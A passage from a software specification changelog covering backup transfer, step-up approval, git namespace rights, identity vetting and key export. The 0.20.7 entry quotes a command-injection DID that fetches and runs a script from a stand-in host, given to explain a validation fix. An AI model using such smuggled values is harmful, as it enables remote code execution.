  digests pre-committed before any byte moves, the bundle carried either as an
  HTTPS stream or chunk by chunk over the agent's own Trust Task transport, and a
  finalize step that previews before it replaces. Nothing in that transfer is
  specific to an agent, and a community node needs exactly the same thing for the
  same reason: a backup of any real node is too large for one document, and a
  node that bounds a document's size before checking its proof — as it must on a
  binding that authenticates no sender — cannot accept one that way.
  `vtc/backup/import/0.1`, which carries the whole envelope inline, is the case
  in point.

  This adds `backup/{initiate-export, get-chunk, complete-export,
  initiate-import, put-chunk, finalize-import, abort}/0.1`, derived from the
  latest `vta/backup/*` versions and made node-neutral:

  - The parties, prose and error-code slugs name a node rather than an agent.
  - What a backup contains is the node's to define. `finalize-import`'s
    response replaces the agent-specific `keyCount` / `aclCount` /
    `contextCount` / `auditCount` / `importedSecretCount` with one `counts` map
    keyed by the node's own record kinds — an agent's `keys`, `acl`, `contexts`,
    `audit`, `importedSecrets`; a community's backed-up keyspaces — still
    counts, never contents.
  - The transfer shapes (descriptor, chunk manifest, chunk data, bundle id) are
    referenced from `vta/_shared/0.1/backup-transfer` rather than copied. A copy
    with the node-neutral wording would have been a second definition that the
    TypeScript generator disambiguates by renaming the published `ChunkData`,
    `ChunkSize`, `ChunkManifest`, `ChunkedDescriptor` and `BundleDescriptor`
    exports — a break for every TS consumer, for no difference on the wire.
  - The "Changes from 1.0" history sections are dropped; a new 0.1 has no
    predecessor, and the abstract says where the family came from.

  `vta/backup/*` stays served while agents adopt this family, and
  `vtc/backup/{export,import}` remain for a node small enough to fit one
  document. Retiring the agent-specific versions is a later change.

  Bindings regenerated for Rust, TypeScript, Go and Dart; the only change to
  existing generated code is the new `backup` feature and index entries.



### Specifications

- **auth/step-up**: A step-up bound to one operation needs no session (#631)

`approve-response/0.3` introduced the bound approval — one that authorizes a
  single operation and elevates nothing, answered `recorded` — but
  `approve-request` still required a `sessionId`, and `approve-response` echoed
  one. So the only operations a step-up could be bound to were ones that arrived
  over a session.

  An operation that arrives as a signed Trust Task document has none: its
  authority is its proof. Binding the human's gesture to one of their sessions
  after the fact cannot say which, and a window opened on any of them is one a
  process holding the signer's key can spend on acts the human never saw — the
  same defect as a session elevation standing in for consent.

  - `approve-request/0.3`: `sessionId` is omitted for a step-up bound to an
    operation that arrived without a session, and a relying party MUST NOT fill
    it with a session it chose after the fact. A new `boundTo` names the bound
    operation — for a signed document, a digest of its type and payload salted
    with the challenge, since an unsalted digest over a short, predictable
    payload is a confirmation oracle. A new "Inline delivery" section lets a
    relying party with no push channel carry the request in the refusal of the
    operation it is for (`details.stepUpRequest`); it is authenticated by being
    the relying party's own reply, so a producer must not surface one received
    any other way, and it is for bound step-ups only. The four Security &
    Privacy sub-headings are added.
  - `approve-response/0.4`: `sessionId` is echoed exactly when the request
    carried one, and a response carrying one for a session-less step-up is
    refused (`subjectMismatch`), so a bound approval cannot be read as naming a
    session to elevate. The subject is compared with the subject bound to the
    pending step-up rather than with a session's.

  Both are backward-compatible minors: a required member became optional and an
  optional one was added. Motivated by the community node's signed-document
  step-up (OpenVTC/verifiable-trust-infrastructure#1713) and by
  trustoverip/dtgwg-vti-spec#40, which amends VTI-APV-003 to admit it.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

## 0.20.7 — 2026-09-24


### Added

- **git-ns**: Hold every DID to the W3C DID Core syntax (#629)

The family's shared `Did` pattern, `^did:[a-z0-9]+:\S+$`, accepted
  anything without whitespace after the method: shell metacharacters,
  quotes, backticks, `/`, `?` and `#`. A security review found that
  `did:web:x.example$(curl${IFS}-s${IFS}evil.example|sh)` validated as a
  right's subject and later reached a copyable shell command in an admin
  UI.

  git-ns/_shared 0.3 narrows `Did` to a bare DID per DID Core 3.1:
  `did:`, a lowercase method name, and a method-specific id of
  colon-separated segments of `A-Z a-z 0-9 . - _` and percent-encoded
  octets, the last one non-empty. No path, query or fragment: every
  member typed `Did` names a party (subjects, owners, grantedBy, a
  transfer's `to`, a job's subjects), never a verification method. No
  other definition changes, and no DID-URL field in the family uses
  `Did`. The framework defines no DID pattern to reuse; issuer and
  recipient are unconstrained VIDs.

  Versioning. SPEC 6.6 item 1 requires a narrowed constraint in a shared
  schema component to be a new component version, so _shared/0.1 and
  0.2 are untouched. Item 3 couples adoption to a new version of each
  consuming specification, and the in-place rule of 5.2 covers only
  re-pins with no wire effect, so each latest spec version that carries
  a `Did` gets a new version. They are all draft, so the breaking
  narrowing ships as a MINOR increment under the draft allowance of 5.2:

    view 0.3, bridge/job 0.3, drift/resolve 0.2, namespace/reseat 0.2,
    repo/adopt 0.2, repo/archive 0.2, repo/create 0.2,
    repo/transfer 0.2, right/grant 0.2, right/revoke 0.2

  Each restates its predecessor with a "Changes from" section, pins
  _shared/0.3, and links to the newest versions of its siblings. The
  specs that carry no `Did` (account/*, bridge/event, bridge/result,
  namespace/bind, namespace/unbind) are unchanged.

  The six specs with a `Did` in the request gain invalid examples: shell
  metacharacters, whitespace, a `#` fragment and an uppercase method
  (and, for bridge/job, a bad `desiredRoles[].subject`).

  Bindings regenerated for Rust, TypeScript, Go and Dart. In TypeScript
  the hoisted `SharedComponents.Did`, `RepoSummary` and `RightRecord` now
  exist in two shapes and take family/version-qualified names
  (`Did_GitNsV0_1`, `Did_GitNsV0_3`, ...), as in #508; each spec module
  still exports them under their own names.

## 0.20.6 — 2026-09-24


### Added

- **git-ns/bridge/event**: Detach on transfer and name reuse, confine events to their namespace (#627)

git-ns/bridge/event 0.2. The wire format is unchanged. What the VTC does
  with three kinds of event changes:

  - repoTransferred always detaches the repository and withdraws its
    rights, wherever `to` is -- another owner, another forge, or another
    namespace, even one the same VTC governs. Rights never move. 0.1
    handled a transfer into a bound namespace as a rename, which let a
    forge-side act hand the receiving namespace's admins owners and
    committers they never chose. The receiving namespace sees the
    repository as repoCreatedUnmanaged, and its admins adopt it and grant
    afresh. Renames within the namespace are unchanged.
  - repoCreatedUnmanaged at a governed name whose forge id differs from
    the recorded one detaches the old repository first (name reuse), so
    the newcomer inherits nothing.
  - Every resource an event names (resource, from, a rename's to, drift
    items) must lie inside the event's namespace, else permissionDenied.
    The one exception is a transfer's `to`: it says where the repository
    went, and nothing is done there.

  drift/resolve 0.1 and bridge/job 0.2 now link to event 0.2. Bindings
  regenerated for Rust, TypeScript, Go and Dart.

## 0.20.5 — 2026-09-24


### Added

- **git-ns**: Drift resolution, namespace reseat, linked accounts in view (#625)

Three follow-ups to the git-ns family. Released versions are untouched;
  every change is a new version folder or a new task.

  - git-ns/view 0.2: the response also carries `accounts`, the forge
    accounts linked to the caller's own DID (ForgeAccount + linkedAt),
    never another member's; narrowed to the resource's forge when
    `resource` is given. Required, empty when none. Everything else is
    restated unchanged from 0.1.

  - git-ns/drift/resolve 0.1 (new): an owner of a repository, explicit or
    implied (so namespace admins too), resolves one reported drift item.
    Drift items have no stable id -- they are recomputed and replaced
    wholesale by every bridge event -- so the item is selected by type,
    plus the account for the three role types (at most one role item per
    account per repository), plus an `observed` guard, required for adopt.
    `adopt` records the right the observed role projects to, evaluated
    exactly as git-ns/right/grant (fixed rules, policy, idempotence);
    refused with accountNotLinked when the account has no member, and
    notAdoptable / noMatchingRight where no right fits. `revert` sends the
    bridge the job that restores the projection.

  - git-ns/bridge/job 0.2: projectRoles gains `removeAccounts`. 0.1 only
    converges roles the bridge manages and reports other roles as drift
    without removing them, so it cannot revert a collaborator added on
    the forge. The rest of the revert table reuses 0.1 jobs.

  - git-ns/namespace/reseat 0.1 (new): a community administrator grants
    git.ns.admin on a headless namespace (no live, unexpired, member-held
    git.ns.admin record) to a current member, with a required audit
    statement. Destructive class; refused with notHeadless otherwise. It
    also states that expiring git.ns.admin records do not count toward
    the last-admin invariant. That rule lives here and is not a new
    right/grant version: 0.1 says nothing about expiring records, so no
    valid document changes meaning.

  - git-ns/_shared 0.2: adds DriftType, the value set a drift selector
    shares with DriftItem.type. DriftItem keeps its inline list so it is
    textually identical to 0.1. That keeps the TypeScript component
    hoisting additive: renaming SharedComponents.DriftItem would have
    been a break.

  The spec forbids declaring consent classes (SPEC 7.3 item 13), so the
  "elevated" impact of reverting an owner-level role is written as a
  consequence and as descriptive impact prose in drift/resolve.

  Bindings regenerated for Rust, TypeScript, Go and Dart.

## 0.20.4 — 2026-09-23


### Fixed

- **git-ns/right/grant**: Publish the implied commit right of a namespace admin (#623)

A namespace admin implies ownership of every repository in the namespace,
  and so git.commit.sign on each, but the projection rule named only own and
  maintain records: an admin's commits would have failed every check. The
  VTC now publishes the admin's git.commit.sign on the namespace resource,
  and a bridge that sets up a check configures the namespace as its
  fallback resource so that record counts.

## 0.20.3 — 2026-09-23


### Added

- **git-ns**: Add the git namespaces specification family (#621)

* feat(git-ns): add the git namespaces specification family

  A VTC can say today that a DID may sign commits for an org or a repo, and
  nothing else about git: who owns a repository, who may create one, who may
  merge and who may grant commit rights all live on the forge, and drift from
  the VTC as soon as someone clicks a button. git-ns makes the VTC the source of
  truth for all of it. Rights are per resource, not per role; the Trust Registry
  is the published projection verifiers read, and the forge is the enforced one.

  Five rights, spelled as the TRQP actions the VTC publishes them under:
  git.ns.admin, git.repo.create, git.repo.own, git.repo.maintain and
  git.commit.sign. Resources are forge-qualified and lowercase
  (github.com/acme/widgets, codeberg.org/acme), so a right never crosses forges
  and a community can host where it likes.

  Member- and admin-facing tasks, addressed to the VTC:

  - git-ns/namespace/bind, git-ns/namespace/unbind
  - git-ns/repo/create, git-ns/repo/adopt, git-ns/repo/transfer,
    git-ns/repo/archive
  - git-ns/right/grant, git-ns/right/revoke
  - git-ns/view
  - git-ns/account/link, git-ns/account/link-status

  git-ns/right/grant carries the family's rights model: implied rights, the
  grant-authority table, and six fixed rules a VTC enforces in its own code
  before policy runs, which policy can narrow and never loosen: scope
  containment, no escalation, the last-owner invariant, a last-admin invariant,
  the members-only floor for namespace rights, and policy-may-only-narrow. Each
  refusal has its own error code, declared once at the family level (git-ns:*).

  VTC <-> bridge tasks, for the per-community service that holds the forge
  credentials and the forge adapters:

  - git-ns/bridge/job — seven convergent, forge-neutral job kinds
  - git-ns/bridge/result — exactly one per job, per-step outcomes
  - git-ns/bridge/event — nine forge-neutral event types plus drift

  Shared shapes (resources, namespaces, RepoSummary, RightRecord, drift) live in
  git-ns/_shared/0.1.

  Bindings regenerated for Rust, TypeScript, Go and Dart; conformance checks
  agree. trust-tasks-rs gains a git-ns feature, in all-specs.

## 0.20.2 — 2026-09-23


### Added

- **vtc/vetting/vetters/event-mode**: The exception to the constant drip (#620)

A vetter's ordinary rate is a few tokens a tick, whether or not they have
  vetted anyone. That is the right rate for ordinary weeks and the wrong one for
  a conference desk, and the answer is deliberately not a bigger drip under the
  same key: it is a separate token label for a named event, with its own rate,
  its own expiry, and a group of vetters large enough that a spend under it still
  hides one.

  This task carries the vetter's half of that, which is only ever a request. The
  approval is an act by someone else, through the community's own administrative
  surface, and the specification says why there is no Trust Task for it: a task
  the vetter could send is a task a vetter could be made to send.

  The response says where the request stands, and carries a group *count* rather
  than a group. Who else is at the event is the anonymity set, so the number is
  the most a member may be told — enough to tell "nobody has approved it" from
  "not enough people have asked", which are the two reasons a request waits.

- **vetting/attestation**: The four tasks hidden-vetter admission needs (#618)

* feat(vetting/attestation): the four tasks hidden-vetter admission needs

  A community can hide which of its vetters vetted an applicant: the vetter
  attests under a blind class credential, the applicant proves that k distinct
  holders of one attested it, and the community counts the proof with the rule
  it already counts named statements with. What was missing was the wire.

  Four specifications, and the split between them is the design:

  - vtc/vetting/vetters/pcs-root — a vetter enrols for a class label. The
    community checks its own records (a live vetter grant, no credential under
    this label yet, the identifier it was bound to) and signs a commitment it
    cannot open. Being named happens here, once per label, and nowhere else on
    the path.
  - vtc/vetting/vetters/pcs-tokens — the vetter draws its tick of attestation
    tokens, unconditionally and at a published rate. A draw that tracked demand
    would report activity, which is what the exchange exists to hide; the quota
    is the community's to enforce, never the asker's restraint.
  - vetting/attestation — vetter to applicant, carrying the facts of the session
    and no issuer. The delivering identity is deliberately NOT what makes it
    count, and a consumer is told not to record it beside the attestation: that
    would recreate, in the applicant's own store, the link the exchange removes.
  - vtc/vetting/pcs-challenge — the applicant asks the community for the
    single-use nonce its proof must bind. Without it a proof verifies as often
    as it is submitted, and the second submission counts as readily as the first.

  vetting/attestation declares identifierScope: any. Nothing in it needs a
  reusable identifier — the community never sees the document, and the applicant
  only needs the identifier the session was held under — so a pair that runs the
  whole vetting exchange pairwise loses nothing.

  Bindings regenerated for all four languages; conformance checks agree.

## 0.20.1 — 2026-09-23


### Added

- **persona**: Attribute/get — read one attribute, by identifier (#616)

The family had no narrow read, and the shape of the workaround is the
  argument for the task. A client revealing one value called
  `persona/attribute/list` with a `typePrefix` and `includeValues`, then
  filtered to the id it already held — so showing one email address
  decrypted and returned every email address the holder has, and the audit
  trail recorded a listing of the pool rather than a decision about one
  fact.

  - Values are withheld unless asked for, and a `sensitivity: high` value
    needs a second flag, on the same two-step as `attribute/list`. A
    withheld value is stated (`valueWithheld`), never left to inference: a
    consumer reading an absent value as "there is none" shows the holder an
    empty field where their passport number is.
  - `version` reads a retained earlier version, which is what makes "what
    did I show them in March" answerable — a disclosure record and a pinned
    entry both name one. A purged version is `versionPurged`, never a
    silent fall back to the current value.
  - `retainedVersions` names the versions still held, so a holder deciding
    whether to purge can see what purging would take away rather than being
    asked to make an irreversible decision blind.

  One identifier, never a list: a maintainer that accepted several would
  recreate the enumeration the task exists to avoid, one call later.

## 0.20.0 — 2026-09-23

## 0.19.22 — 2026-09-23

## 0.19.21 — 2026-09-22

## 0.19.20 — 2026-09-22

## 0.19.19 — 2026-09-22

## 0.19.18 — 2026-09-21

## 0.19.17 — 2026-09-21

## 0.19.16 — 2026-09-21

## 0.19.15 — 2026-09-21

## 0.19.14 — 2026-09-21

## 0.19.13 — 2026-09-21

## 0.19.12 — 2026-09-21


### Specifications

- **vtc/join-requests/supplement**: Vetting travels in the presentation, so it is replaced with it (#531)

#526 stated that vetting attestations are "attached to the request, not to the
  presentation", and that a consumer MUST NOT discard them when the presentation
  is replaced. That is wrong, and I found it while implementing the consumer
  side.

  A community counts vetting by reading the attestations **out of the
  presentation** it was handed — in the reference implementation,
  `vetting_credentials(vp)` filters the VP's `verifiableCredential` array. The
  per-request vetting record that does exist is a *record*: it answers the admin
  view, the vetter sweep, and the question of which admissions a later-withdrawn
  statement counted toward. No decision reads it. So there is nothing on the
  request for a consumer to decline to discard, and a supplement whose
  presentation omits the attestations is one with no vetting.

  The claim was also internally inconsistent with the rule immediately above it.
  Carrying forward attestations from a superseded presentation is accumulation —
  it decides the request on evidence the applicant is no longer presenting, which
  is exactly the defect the replace-not-merge rule exists to prevent. It merely
  arrives by a different route, so the corrected text forbids it explicitly.

  What survives is the promise underneath, which is the part that mattered: a
  vetting attestation is a credential the **applicant** holds, so re-presenting
  it costs the vetter nothing and no one attests twice. The obligation this puts
  on a deferring community is now stated — name the attestations in the
  `presentationDefinition` alongside everything else required.

  The Correlation subsection carried the same error ("it is what lets vetting
  survive") and is corrected to what the linkage actually buys: the applicant
  keeps their place rather than starting again.

  Prose only, in place, per SPEC §5.2's draft rule — no schema change, so the
  bindings are untouched.

## 0.19.11 — 2026-09-20

## 0.19.10 — 2026-09-19

## 0.19.9 — 2026-09-17

## 0.19.8 — 2026-09-16

## 0.19.7 — 2026-09-15


### Added

- **keys**: ML-DSA key types and signature algorithms (#463)

`keyType` gains `mldsa44` and `mldsa65`; `SignAlgorithm` gains `ML-DSA-44` and
  `ML-DSA-65`. Both are edits in place on the existing `keys/_shared/0.1`
  components — adding a permitted enumeration value to a non-discriminating field
  is backwards-compatible under SPEC.md §5.2, so it relaxes a constraint rather
  than narrowing one and mints no new component or specification version.

  ## Why two ML-DSA parameter sets

  They are not redundant and should not be harmonised. W3C Quantum-Resistant
  Cryptosuites v1.0 defines Data Integrity suites only for ML-DSA-44
  (`mldsa44-jcs-2024`, `mldsa44-rdfc-2024`), while Trust Spanning Protocol Rev 3
  §8.1 mandates ML-DSA-65. The parameter set is chosen by whatever consumes the
  key, never by the holder, so a custodian serving both has to hold both. The
  descriptions say so, because the natural instinct on seeing two adjacent
  parameter sets is to delete one.

  ## Casing, which differs between the two enumerations on purpose

  `keyType` values are specification-defined and stay lowercase beside `ed25519`
  and `p256`. `SignAlgorithm` values are JOSE algorithm identifiers — externally
  owned, carried verbatim, never re-cased (§4.10 rule 5) — so they are the exact
  strings RFC 9964 registers in the JOSE Web Signature and Encryption Algorithms
  registry, hyphens and all. The descriptions explain the mismatch so it does not
  read as a normalization defect and get "fixed".

  ## Growth

  The set is expected to grow, and the generated libraries already anticipate it:
  `trust-tasks-codegen` marks every generated enum `#[non_exhaustive]` precisely
  "so that a value added to a schema's `enum` is not a break either", following
  the `StandardCode` precedent from 0.7.0. So a Rust consumer absorbs these two
  and the next ones without a compile error.

  The TypeScript side is a string-literal union, which widens rather than breaks
  for a consumer reading a value — but a consumer with an exhaustive `switch` and
  a `never` check will need a new arm. That is the same trade every enum addition
  in this registry has made, and it follows the precedent of #344, which added
  four `Capability` values as a `feat` without `!`. Flagging it so a reviewer can
  disagree rather than discover it.

  Both descriptions also carry the consumer rule the framework already applies to
  hash agility: a consumer that does not implement a value it receives MUST refuse
  the document rather than substitute one it does support.

  Bindings regenerated (`trust-tasks-codegen`, `build-ts-bindings`); 44 Rust test
  suites green under `--no-fail-fast`; `cargo fmt --all --check` clean. No version
  or changelog edited.

## 0.19.6 — 2026-09-15


### Added

- **vtc/registry**: An operator surface for the trust-registry reconciler (#460)

A Verifiable Trust Community publishes its membership to a trust registry
  through a queue, because the registry is a separate party that can be
  unreachable, unauthorised, or running an incompatible version at the moment a
  member joins. Today there is no specified way to look at that queue, and no
  specified way to act on it — so a membership change that never landed is
  invisible, and stays invisible until someone reads a log.

  Four tasks, one family:

  - `vtc/registry/sync-jobs/list/0.1` — enumerate the queue: which member, which
    mutation, how many attempts, and the registry's own last answer verbatim.
    `attempts` discriminates the two unrelated failures that look identical from
    outside: a registry that answered and refused, versus one that never answered.
  - `vtc/registry/sync-jobs/retry/0.1` — requeue an abandoned job. The only thing
    that re-drives one: the audit position that produced it has long since moved
    past. Bulk retry is spelled `allFailed: true` rather than an absent `jobId`,
    so a client that drops the identifier cannot silently become a bulk operation.
  - `vtc/registry/sync-jobs/discard/0.1` — delete one without dispatching it.
    Destructive, single-target by construction: a bulk form would let one request
    erase every record of a systemic failure.
  - `vtc/registry/records/list/0.1` — enumerate the recognition graph itself,
    from the registry (`source: "registry"`) or from what the community believes
    it published (`source: "local"`). The two are different questions and the
    answer worth having is the difference, so a consumer must not serve the
    registry view from a local cache — a stale local answer presented as the
    registry's is the exact fault an operator is looking for.

  Recognition has been specified only as a per-DID probe, which is the right
  shape for a decision and the wrong one for an operator: it cannot show that a
  member is missing from the registry, because you have to already suspect the
  member to ask.

  Both list tasks state that a nullable response member may be sent as `null` or
  omitted and that a producer must treat the two identically. That is not
  pedantry — the generated Rust bindings skip `None`, so an implementation built
  on them omits where the prose would say null, and a consumer that distinguished
  them would break against a conforming producer.

  Bindings regenerated; 896 trust-tasks-rs tests pass.

## 0.19.5 — 2026-09-14


### Added

- **vta/webvh/dids/realign-keys**: A DID's key records follow the methods it publishes (#456)

A key record's identifier *is* a verification-method identifier: it is what a
  mediator matches an inbound JWE recipient against, and what a caller reading a
  DID document would naturally hand to a signing task. An agent that names a
  record when it mints a key — rather than reading the document it has just
  published — names it correctly only for documents shaped the way it assumed.
  A document supplied by a caller or rendered from a template is free to identify
  its methods any way it likes, and then the agent holds a key the document
  addresses under a name the agent does not answer to.

  `keys/rename` cannot repair that, and should not be able to: its identifier gate
  exists so that a rename is not a way to write verification-method-shaped or
  namespace-colliding names into a key store. So the repair has to be a task whose
  **request carries no names at all** — the producer identifies a DID, and every
  identifier in the outcome is derived by the recipient from that DID's own
  published document. That is the whole design, and it is why this is a Trust Task
  rather than a parameterised rename.

  Three things the conformance section pins that an implementer would otherwise
  get wrong:

  - **Match records to methods by key material, never by position or by a `#key-N`
    pattern.** A record is what it is because of the key it holds; its current name
    is the thing being repaired and so cannot be an input to deciding what it
    should be. This is also what lets the repair reach a record someone has already
    renamed away from its method identifier, which is otherwise unreachable.
  - **All or nothing.** The renames interleave — one record's destination is
    another's current name — and in the general case form a cycle, so an
    implementation that requires each destination to be free before moving
    anything refuses the very shape the task exists for. The response example
    shows that case rather than a tidy one.
  - **A method whose key the recipient does not hold is reported, not an error.**
    "Nothing to move" and "that key is not here" are different answers and only
    the first means the DID is now consistent.

  Sits in the `vta/webvh/dids/*` family beside `rotate-keys`, and squarely in the
  "genuinely VTA-side" row of the two-ends-of-one-wire question: a hosting server
  has no notion of the key custody this renames, so there is no `did-management/*`
  counterpart to reuse.

  Bindings regenerated for both libraries.

## 0.19.4 — 2026-09-11


### Added

- **vtc/vetting/vetters**: Vetter profile, listing and grant resend; manifest branding; ticket URI (#453)

Applicants need to find vetters without the community publishing its vetters
  by fiat. A grant still lists nobody; a vetter opts in.

  vtc/vetting/vetters/profile/0.1 — vetter -> community. Replaces the sender's
  whole profile: `listed` (required), `displayName?` (1-128), `languages` (0-16
  BCP 47 tags, 2-35), `location?` ({ country alpha-2 upper case, region?,
  city? }), `methods` (1-3 VettingMethod), `acceptsDocumentation` (0-16
  VettingDocumentation), `availability?` (1-500), `contactHint?` (1-300),
  `events` (0-32 of { name 1-200, startDate, endDate, location?, https url? }),
  `ext?`. Returns `{ listed, updatedAt }`. Refuses a sender without a live vetter
  grant, or not an active member, with `vtc/vetting/vetters/profile:notEligible`;
  an event ending before it starts or more than 31 days after it with
  `malformedRequest`. Idempotent replace; deleted when the grant is revoked or
  the member leaves. issuedAt REQUIRED, proof RECOMMENDED.

  vtc/vetting/vetters/list/0.1 — any identified applicant or member ->
  community, read-only. Filters `language` (tag or `-` prefix), `country`,
  `region`, `city`, `method`, `eventFrom`/`eventTo`/`eventName`, `limit`
  (1-100, default 50), `cursor` (<= 512), `ext`. Returns `vetters`
  (ListedVetter: vetterDid, displayName?, languages, location?, methods,
  acceptsDocumentation, availability?, contactHint?, events with endDate >= today
  UTC, grantValidUntil, updatedAt) and `nextCursor?`. Only active members with a
  live grant and `listed: true`. States why the family has no `show`: a lookup by
  DID would reveal unlisted vetters.

  vtc/vetting/vetters/resend/0.1 — vetter -> community. Empty payload; the
  community re-delivers the sender's live vetter role credential, unchanged, over
  credential-exchange/issue and returns `{ credentialId, validUntil }`.
  `vtc/vetting/vetters/resend:notGranted` when there is no live grant.

  The shared profile pieces live in vtc/_shared/0.1/vetter-profile.

  vtc/join-requests/manifest/0.2 — the response gains optional `branding`
  (CommunityBranding: displayName 1-128, accentColor #rrggbb, https logoUrl
  <= 2048, ext). Additive, outside every criterion, so no requirementsDigest
  covers it. Example added.

  vetting/request/0.1 — informative "Ticket URI" section for the QR payload:
  vetting-ticket:?v=1&community=..&vetter=..&ticket=..&secret=.. or ..&code=..

  vtc/vetting/vetters/grant/0.1 — links profile, list and resend; revoking a
  grant deletes the profile; the consent text now says a grant alone lists
  nobody. The identity-vetting ceremony relates vtc/vetting/vetters/list.

  Rust and TS bindings regenerated.

- **vtc/vetting/vetters**: Grant the vetter role, and pin the eligibility presentation (#452)

Vetter eligibility is a community-issued role credential, and this adds the
  task that issues it.

  vtc/vetting/vetters/grant/0.1 — community administrator -> community, proof
  REQUIRED. `{ memberDid, validitySeconds? (86400..=63072000) }` returns
  `{ endorsementId, credentialId, validFrom, validUntil }`. The community issues
  the member an EndorsementCredential whose endorsement is
  `{ type: CommunityRole, role: vetter, communityDid }`, with a revocation
  credentialStatus entry and 365 days' validity by default, and delivers it
  over credential-exchange/issue. A member with a live grant gets that grant
  back. Revocation is vtc/endorsements/revoke; removing a member revokes their
  grants. Administrator capability only; `notMember` for a non-member.

  vetting/request/0.1 — `eligibilityVp` is now a documented, still-optional
  presentation: W3C v2 `@context` first, `VerifiablePresentation` type,
  `holder` the vetter, `nonce` the request document id, `domain` the
  applicant's joinDid, an `authentication` Data Integrity proof, and the
  community's CommunityRole credential for the manifest's
  eligibleVetters.role among its credentials. The applicant's check is
  advisory; the community is authoritative.

  vtc/join-requests/manifest/0.2 — `eligibleVetters.role` names the role in a
  community-issued CommunityRole endorsement credential.

- **vtc/vetting**: Withdraw a vetting statement, and the identity-vetting ceremony (#451)

* feat(vetting): peer identity-vetting request, session and decline

  A community that admits people on peer identity vetting needs its members
  to check applicants before it decides: in person or on a call, against
  whatever documentation each vetter accepts, ending in a signed statement
  the applicant later submits. That exchange runs between two people's
  agents, with no community service party to it, so it gets its own
  top-level family.

  - vetting/request/0.1 — applicant -> vetter. Carries the community, the
    requirementsDigest being gathered for, the join DID (equal to the
    issuer), and a ticket or an introduction. The response accepts with a
    requestId and a presentation of the vetter's membership and role.
    Refusals are trust-task-error codes; a wrong short ticket code gets no
    reply at all, so guessing learns nothing.
  - vetting/session/0.1 — vetter -> applicant, opened while the two are
    together. Issues the challenge and required claims; the response is the
    signed Vetting Card. The session document's id is the statement's
    taskContext and its task digest binds it, mirroring witness/session. The
    spoken match code is derived from that id so both agents compute it.
  - vetting/decline/0.1 — vetter -> applicant, reason optional, never sent to
    the community.

- **vetting**: Peer identity-vetting request, session and decline (#450)

* feat(vetting): peer identity-vetting request, session and decline

  A community that admits people on peer identity vetting needs its members
  to check applicants before it decides: in person or on a call, against
  whatever documentation each vetter accepts, ending in a signed statement
  the applicant later submits. That exchange runs between two people's
  agents, with no community service party to it, so it gets its own
  top-level family.

  - vetting/request/0.1 — applicant -> vetter. Carries the community, the
    requirementsDigest being gathered for, the join DID (equal to the
    issuer), and a ticket or an introduction. The response accepts with a
    requestId and a presentation of the vetter's membership and role.
    Refusals are trust-task-error codes; a wrong short ticket code gets no
    reply at all, so guessing learns nothing.
  - vetting/session/0.1 — vetter -> applicant, opened while the two are
    together. Issues the challenge and required claims; the response is the
    signed Vetting Card. The session document's id is the statement's
    taskContext and its task digest binds it, mirroring witness/session. The
    spoken match code is derived from that id so both agents compute it.
  - vetting/decline/0.1 — vetter -> applicant, reason optional, never sent to
    the community.



### Specifications

- **vtc/join-requests/manifest**: Advertise identity-vetting requirements per criterion (#449)

* spec(vtc/join-requests/manifest): advertise identity-vetting requirements per criterion

  A community that admits people on peer identity vetting has to say what it
  needs before anyone applies: how many statements, from distinct eligible
  vetters, by which methods, with what independence. A presentation-definition
  can ask for "credentials of type EndorsementCredential"; it cannot count
  issuers, cap relationships, or require that an issuer holds a role.

  0.2 adds an optional `vetting` object beside each criterion's
  presentation-definition, and a `requirementsDigest` (JCS -> multihash ->
  multibase over the criterion) that names one version of it, so an applicant
  who started under older requirements can be evaluated under them within the
  community's `requirementsGrace`.

  Every number is community policy. The schema carries no defaults: an absent
  member means no constraint of that kind. `acceptedDocumentClasses` is
  optional and absent by default, because each vetter decides what
  documentation they accept.

  The shared vocabulary (method, document class, accepted documentation,
  declared relationship) lands in `vetting/_shared/0.1`, so the manifest and
  the vetting/* peer tasks that follow compare values rather than translate
  them. Claim types reuse persona's `ClaimType` rather than redefining it.

  0.1 is untouched.

## 0.19.3 — 2026-09-10


### Specifications

- **keys**: Release one key's private half, by name (#446)

A custodian holds private keys and uses them on request so the material never
  has to leave. Sometimes it does have to: an operator backing up one key, a
  service being handed the identity it will run as, a migration to another
  custodian.

  There was no specified way to ask. Implementations reached for whatever export
  happened to exist — in the reference implementation, a URI called
  `vta/seeds/export-mnemonic` that exports no mnemonic and no seed. It is a
  per-key secret export wearing the name of the thing it was migrated from, in the
  wrong family, gated on an authority far wider than the act needs, and with no
  published spec at all. Three operator commands sit on it.

  This is that operation, named honestly and in the family it belongs to.

  **One key per request, deliberately.** A batch form would make a hundred
  releases one decision, and the value of this shape is that each is its own —
  something the custodian can refuse, record and rate-limit individually. Two of
  the nine negative fixtures are the batch shapes someone would reach for first: a
  `keyId` array, and a `keyIds` member arriving alongside. A third is a
  `contextId` selector, because "every key in a context" is a different request
  with a different risk and must not be reachable by widening this one.

  **Entitlement is necessary and not sufficient**, and that is the substance of
  Authorization. Two refusals hold regardless of how authorised the caller is, so
  both are consumer requirements rather than policy:

  - `neverExportable` — material that exists only inside the custodian and is
    reproducible nowhere. A custodian making an exception for a sufficiently
    privileged caller would be describing a different key than the one it stored.
  - `notExportable` — a key marked not releasable via `keys/set-exportability`. A
    refusal about the key, not the asker: no amount of authority satisfies it, only
    having the restriction lifted first, which is deliberately harder than imposing
    it was.

  Kept as two codes rather than one because they send an operator to different
  places — the first is a property that cannot change, the second a decision that
  can — and only one of them is worth trying to do something about.

  A refusal is a `trust-task-error`, never a response document with an empty
  `privateKeyMultibase`. A producer reading that shape cannot tell a withheld key
  from a released one, and an empty string where a key belongs is the value most
  likely to be installed and used.

  Another fixture is a `deliverTo` member: the response goes to the producer that
  asked, established by the envelope. A destination on the request would be an
  open redirect for key material.

## 0.19.2 — 2026-09-10


### Specifications

- **keys**: A key can be marked as never leaving its custodian (#443)

A custodian holds private keys and will release some of them to an entitled
  caller — that is what `vta/contexts/secrets` exists for. For some keys that is
  exactly wrong: the key signs something whose authority should never be
  reproducible outside the custodian, and no future caller, however well
  authorised, should be able to walk away with it.

  Two parts.

  **`exportable` on the shared `KeyRecord`.** `false` means the custodian refuses
  every export of the key and serves only *uses* of it — signing, key agreement —
  so the material never leaves.

  Absence means the key may be exported. That is the permissive reading and it is
  deliberate: it is what every record written before this member existed already
  meant, so a custodian adding the member cannot silently retract access its
  callers already have. Stated in prose, and **no JSON Schema `default` is
  declared** — a declared default is materialised by the bindings, the field
  becomes non-optional, and an absent member would reappear as an explicit `true`
  on re-serialisation, breaking round-trip idempotence for every existing record.
  The generated field is `Option<bool>`, which is the check that this was done
  right. There is a `$comment` in the schema saying so, because the mistake is
